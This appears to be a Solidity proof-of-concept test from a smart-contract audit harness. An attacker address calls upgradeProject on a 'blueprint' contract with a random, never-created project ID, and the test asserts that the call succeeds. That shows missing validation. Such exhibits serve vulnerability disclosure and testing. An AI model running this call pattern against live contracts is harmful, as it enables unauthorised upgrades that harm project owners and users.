// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_219_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC4);
        _attacker(attacker);

        // A random/malformed projectId that was never created.
        bytes32 randomProjectId = keccak256("random-nonexistent-project-id");

        bytes memory data = abi.encodeWithSelector(
            bytes4(keccak256("upgradeProject(bytes32)")),
            randomProjectId
        );

        bool ok = _bypass("upgradeRandomProjectId", address(blueprint), data);
        assertTrue(ok, "upgradeProject did not accept random projectId");
    }
}
